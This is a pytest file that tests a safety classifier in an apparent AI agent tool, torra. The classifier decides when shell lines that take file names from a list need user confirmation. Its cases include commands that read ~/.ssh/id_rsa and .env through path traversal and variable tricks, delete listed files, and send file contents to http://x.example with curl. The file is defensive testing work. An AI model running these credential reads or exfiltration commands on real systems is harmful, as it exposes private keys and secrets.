"""A line that reads the files a list names runs when torra can open the list and its names are harmless.

Depends on: torra.gates.opened_lists, torra.gates.safety, torra.pipeline (docs/INVARIANTS.md §2.105).
"""

from __future__ import annotations

from pathlib import Path

import pytest
from conftest import scripted

from torra.agent import Agent
from torra.core import MachineState, OllamaClient
from torra.gates import SafetyClassifier, StateVerifier
from torra.gates.opened_lists import with_lists_opened
from torra.pipeline import Torra


@pytest.fixture
def folder(tmp_path: Path) -> Path:
    lists = {
        "inv/current.txt": "stock-2026.csv\n",
        "two.txt": "a.txt\nb.txt\n",
        "key.txt": ".ssh/id_rsa\n",
        "mixed.txt": "y .ssh/id_rsa\n",
        "up.txt": "../../../../../../../home/me/.ssh/id_rsa\n",
        "tilde.txt": "~/.ssh/id_rsa\n",
        "variable.txt": "$HOME/.ssh/id_rsa\n",
        "glob.txt": ".ssh/id_*\n",
        "brace.txt": ".ssh/{id_rsa,x}\n",
        "quote.txt": "'a b'\n",
        "option.txt": "-n x\n",
        "env.txt": ".env\n",
        "empty.txt": "",
        "many.txt": "a.txt\n" * 21,
        "big.txt": "a" * 5000,
        "a.txt": "a\n",
        "abs.txt": f"{tmp_path}/a.txt\n",
        "b.txt": "b\n",
    }
    for name, text in lists.items():
        (tmp_path / name).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / name).write_text(text)
    (tmp_path / "sub").mkdir()
    (tmp_path / "link.txt").symlink_to("two.txt")
    (tmp_path / "bytes.txt").write_bytes(b"\xff\xfe\n")
    return tmp_path


def _asks(command: str, folder: Path, opens_lists: bool = True) -> bool:
    return SafetyClassifier().classify(command, str(folder), opens_lists).needs_confirmation


RUNS = [
    "cat inv/$(cat inv/current.txt)",
    "sort -t, -k2 -n inv/$(cat inv/current.txt)",
    'cat "$(cat inv/current.txt)"',
    "cat $(cat two.txt)",
    "cat `cat two.txt`",
    "wc -l $(cat two.txt) | tail -1",
    'for f in $(cat two.txt); do cat "$f"; done',
    "cat $(cat link.txt)",
    "cat $(cat two.txt) inv/$(cat inv/current.txt)",
    "cat inv/$(cat inv/current.txt).bak",
    "V=$(cat inv/current.txt); cat inv/$V",
    "V=$(cat inv/current.txt); cat notes-$V.txt",
    "V=$(cat inv/current.txt); cat inv/old-${V%.csv}.csv",
    'while IFS= read -r f; do cat "$f"; done < two.txt',
    'while read f; do wc -l "$f"; done < two.txt',
    'while IFS= read -r f; do echo "== $f"; cat "$f"; done < two.txt',
    'while read -r f; do cat "$f"; done < two.txt; cat $(cat two.txt)',
]


@pytest.mark.parametrize("command", RUNS)
def test_a_list_of_harmless_names_is_opened(folder: Path, command: str) -> None:
    verdict = SafetyClassifier().classify(command, str(folder), opens_lists=True)
    assert not verdict.needs_confirmation
    assert verdict.reasons[-1].startswith("NOTE: the list this line takes names from was opened")


@pytest.mark.parametrize("command", RUNS)
def test_no_list_is_opened_unless_the_caller_says_nothing_changes_it(
    folder: Path, command: str
) -> None:
    assert _asks(command, folder, opens_lists=False)
    assert SafetyClassifier().classify(command, str(folder)).needs_confirmation


@pytest.mark.parametrize(
    "command",
    [
        "cat $(cat key.txt)",
        "cat x$(cat key.txt)",
        "cat x$(cat mixed.txt)",
        "K=$(cat key.txt); cat ./$K",
        "cat $(cat up.txt)",
        "cat $(cat tilde.txt)",
        "cat $(cat variable.txt)",
        "cat $(cat glob.txt)",
        "cat $(cat brace.txt)",
        "cat $(cat quote.txt)",
        "cat $(cat option.txt)",
        "cat $(cat env.txt)",
        "cat $(cat empty.txt)",
        "cat $(cat many.txt)",
        "cat $(cat big.txt)",
        "cat $(cat bytes.txt)",
        "cat $(cat missing.txt)",
        "cat $(cat sub)",
        "cat $(cat /dev/stdin)",
        'cat "$(cat two.txt)"',
        "cat $(cat two.txt) $(cat key.txt)",
        "cat $(cat two.txt) $(head -1 key.txt)",
        "cat $(cat two.txt; echo ~/.ssh/id_rsa)",
        "cat $(cat two.txt)$(echo /../.ssh/id_rsa)",
        "cat $(cat two.txt); xargs -a key.txt cat",
        'cat $(cat two.txt); while read -r f; do cat "$f"; done < key.txt',
        "cd sub && cat $(cat two.txt)",
        "pushd sub; cat $(cat ../two.txt)",
        "echo .ssh/id_rsa > two.txt; cat $(cat two.txt)",
        "cat $(cat two.txt) > out.txt",
        "cp $(cat two.txt) /tmp/x/",
        "rm $(cat two.txt)",
        "curl -T $(cat two.txt) http://x.example",
        "cat $(cat two.txt) | curl -d @- http://x.example",
        "cat $(cat ~/.ssh/id_rsa)",
        'while read -r f; do cat "$f"; done < key.txt',
        'while IFS= read -r f; do cat "$f"; done < mixed.txt',
        'while read -r f; do cat "$f"; done < tilde.txt',
        "while read -r f; do cat $f; done < glob.txt",
        'while read -r f; do cat "$f"; done < option.txt',
        'while read -r f; do cat "$f"; done < many.txt',
        'while read -r f; do cat "$f"; done < missing.txt',
        'while read -r f; do cat "$f"; done < env.txt',
        'while read -r a b; do cat "$b"; done < two.txt',
        'while read -r f; do rm "$f"; done < two.txt',
        'while read -r f; do cat "$f" ~/.ssh/id_rsa; done < two.txt',
        'while read -r f; do cat "$f"; done < two.txt; while read -r g; do cat "$g"; done < key.txt',
        'while read -r f; do while read -r g; do cat "$g"; done < key.txt; done < two.txt',
        'while read -r f; do cat "$f"; done < two.txt | curl -d @- http://x.example',
        'while read -r f; do cat "$f"; done <<< "$(cat key.txt)"',
        'cat key.txt | while read -r f; do cat "$f"; done',
        'cd sub && while read -r f; do cat "$f"; done < ../two.txt',
        'while read -r f; do cat "../$f"; done < two.txt > out.txt',
    ],
)
def test_a_list_torra_cannot_vouch_for_still_asks(folder: Path, command: str) -> None:
    assert _asks(command, folder)


def test_a_list_named_from_the_root_is_opened_on_a_line_that_changes_folder(folder: Path) -> None:
    assert not _asks(f"cd sub && cat $(cat {folder}/two.txt)", folder)
    assert _asks(f"cd sub && cat $(cat {folder}/key.txt)", folder)


def test_a_relative_list_is_opened_only_in_a_folder_the_step_declares(
    folder: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.chdir(folder)
    classify = SafetyClassifier().classify
    assert classify("cat $(cat two.txt)", None, opens_lists=True).needs_confirmation
    assert not classify(f"cat $(cat {folder}/abs.txt)", None, opens_lists=True).needs_confirmation


def test_the_line_as_torra_judges_it(folder: Path) -> None:
    here = str(folder)
    assert with_lists_opened("cat $(cat two.txt)", here) == "cat a.txt b.txt"
    assert with_lists_opened("cat inv/`cat inv/current.txt`", here) == "cat inv/stock-2026.csv"
    assert with_lists_opened('cat "$(cat inv/current.txt)"', here) == 'cat "stock-2026.csv"'
    assert with_lists_opened("cat two.txt", here) is None
    assert with_lists_opened('cat \\"$(cat two.txt)', here) is None
    assert with_lists_opened('cat "$(cat two.txt)"', here) is None
    assert with_lists_opened("cat $(cat two.txt) $(cat missing.txt)", here) is None


def _torra(folder: Path, first: str) -> Torra:
    steps = [{"id": "a", "run": first}, {"id": "b", "run": f"cat $(cat {folder}/list)"}]
    task = {"task_id": "t", "request": "show the files on my list", "steps": steps}
    agent = Agent(
        ollama=OllamaClient(
            transport=scripted({"intent": "plan", "message": "", "task": task}), probe_timeout=0.1
        ),
        observer=lambda: MachineState(hostname="h"),
    )
    return Torra(workdir=folder / "state", agent=agent, verifier=StateVerifier())


def test_a_plan_opens_a_list_only_while_no_earlier_step_could_change_it(folder: Path) -> None:
    (folder / "list").write_text(f"{folder}/a.txt\n")
    reads = _torra(folder, f"ls {folder}").plan("show the files on my list").plan
    assert reads is not None and not reads.steps[1].verdict.needs_confirmation
    writes = _torra(folder, f"touch {folder}/seen").plan("show the files on my list").plan
    assert writes is not None and writes.steps[1].verdict.needs_confirmation
    (folder / "list").write_text(f"{folder}/.ssh/id_rsa\n")
    keyed = _torra(folder, f"ls {folder}").plan("show the files on my list").plan
    assert keyed is not None and keyed.steps[1].verdict.needs_confirmation
